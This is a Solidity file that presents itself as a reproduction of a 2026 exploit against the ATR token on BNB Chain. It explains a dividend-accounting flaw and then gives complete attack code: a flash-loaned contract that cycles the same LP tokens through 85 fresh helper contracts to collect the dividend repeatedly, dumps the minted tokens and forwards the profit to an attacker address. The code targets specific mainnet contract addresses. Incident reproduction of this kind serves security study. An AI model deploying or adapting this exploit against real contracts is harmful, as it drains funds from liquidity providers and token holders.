// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.27;

// Playground reproduction of the 2026-12-14 ATR incident (BNB Chain).
//
// ATR takes 2% of every pair trade into feihongpool and pays it to LP holders. feihong(), called on
// every transfer, closes a dividend round once feihongpool >= _maxfeihong, pushing
// feihongpool / pair.totalSupply() into feihongdetail, then credits the transfer's sender with
//     feihongdetail[last] * pair.balanceOf(sender)
// whenever userfeihong[sender] is behind the last round. The claim is recorded PER ADDRESS, the LP
// balance is read at claim time, and the credit is minted straight into _balances with nothing backing
// it. So the SAME LP token, moved through a fresh address, is paid the dividend again and again.
//
// Same call path as the Foundry suite, no cheats. All working capital is a PancakeV3 flash loan; no
// seed is needed. Each round: buy ATR (its 2% fee closes a round at the old LP supply), add liquidity,
// pass the LP through 85 fresh helper contracts (each re-claims the dividend), sell the minted ATR,
// remove the liquidity, sell the rest, repay the loan. Run twice, as the two attack transactions did.
// The attacker keeps ~2940 USDT (2475.85 + 463.98); it is sent to the attacker EOA at the end.

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function transfer(address, uint256) external returns (bool);
    function totalSupply() external view returns (uint256);
}

interface IPair is IERC20 {
    function getReserves() external view returns (uint112, uint112, uint32);
    function swap(uint256, uint256, address, bytes calldata) external;
    function mint(address) external returns (uint256);
    function burn(address) external returns (uint256, uint256);
}

interface IATR is IERC20 {
    function get_maxfeihong() external view returns (uint256);
}

interface IPancakeV3Pool {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

// Holds the LP for one zero-amount ATR transfer, which makes ATR credit this address, then returns everything.
contract LpHolder {
    function claim(IERC20 atr, IERC20 lp) external {
        atr.transfer(address(this), 0);
        atr.transfer(msg.sender, atr.balanceOf(address(this)));
        lp.transfer(msg.sender, lp.balanceOf(address(this)));
    }
}

contract Exploit {
    IERC20 constant USDT = IERC20(0x55d398326f99059fF775485246999027B3197955);
    IATR constant ATR = IATR(0x8F5505762ec93e8F2D86BeF8ecdD8fdFe456ac25);
    IPair constant PAIR = IPair(0x9698556cE748863659aAA7de16f678EDEA73eDdd); // token0 = USDT, token1 = ATR
    IPancakeV3Pool constant FLASH_POOL = IPancakeV3Pool(0x172fcD41E0913e95784454622d1c3724f546f849); // USDT/WBNB 0.01%
    address constant ATTACKER = 0x1111111111111111111111111111111111111111;
    uint256 constant BUY_RESERVE_MULTIPLE = 4;
    uint256 constant HELPERS = 85;

    function run() external payable {
        _round(); // first attack transaction
        _round(); // second attack transaction
        uint256 profit = USDT.balanceOf(address(this));
        require(profit > 0, "no profit");
        USDT.transfer(ATTACKER, profit);
    }

    function _round() internal {
        (uint256 r0,,) = PAIR.getReserves();
        FLASH_POOL.flash(address(this), r0 * BUY_RESERVE_MULTIPLE * 4, 0, "");
    }

    function pancakeV3FlashCallback(uint256 fee0, uint256, bytes calldata) external {
        require(msg.sender == address(FLASH_POOL));
        (uint256 r0,,) = PAIR.getReserves();
        uint256 buyUsdt = r0 * BUY_RESERVE_MULTIPLE;
        uint256 loan = buyUsdt * 4;

        // 1. Buy ATR. 2% of the ATR leaving the pair goes to feihongpool, which passes _maxfeihong.
        swapIn(USDT, buyUsdt);

        // 2. Add liquidity with half of the ATR. This transfer closes the dividend round at the LP supply
        //    before our mint: feihongdetail gets feihongpool / totalSupply.
        uint256 lp;
        {
            uint256 atrIn = ATR.balanceOf(address(this)) / 2;
            uint256 cap = ATR.get_maxfeihong() * 50 - 1e18;
            if (atrIn > cap) atrIn = cap;
            ATR.transfer(address(PAIR), atrIn); // the pair receives 90%
            (uint256 u, uint256 a,) = PAIR.getReserves();
            uint256 usdtIn = (ATR.balanceOf(address(PAIR)) - a) * u / a;
            USDT.transfer(address(PAIR), usdtIn);
            lp = PAIR.mint(address(this));
        }

        // 3. Pass the LP through fresh addresses. Each is credited feihongdetail[last] * lp ATR, from nothing.
        for (uint256 i = 0; i < HELPERS; i++) {
            LpHolder h = new LpHolder();
            PAIR.transfer(address(h), lp);
            h.claim(ATR, PAIR);
        }

        // 4. Sell the credited ATR, remove the liquidity, sell the ATR that comes back.
        swapIn(ATR, ATR.balanceOf(address(this)));
        PAIR.transfer(address(PAIR), lp);
        PAIR.burn(address(this));
        swapIn(ATR, ATR.balanceOf(address(this)));

        USDT.transfer(address(FLASH_POOL), loan + fee0);
    }

    // Swaps `amount` of `tokenIn` for the other token directly on the pair; ATR arrives at the pair less its fee.
    function swapIn(IERC20 tokenIn, uint256 amount) internal {
        (uint256 r0, uint256 r1,) = PAIR.getReserves();
        tokenIn.transfer(address(PAIR), amount);
        if (address(tokenIn) == address(USDT)) {
            uint256 inAmt = USDT.balanceOf(address(PAIR)) - r0;
            PAIR.swap(0, inAmt * 9975 * r1 / (r0 * 10000 + inAmt * 9975), address(this), "");
        } else {
            uint256 inAmt = ATR.balanceOf(address(PAIR)) - r1;
            PAIR.swap(inAmt * 9975 * r0 / (r1 * 10000 + inAmt * 9975), 0, address(this), "");
        }
    }
}
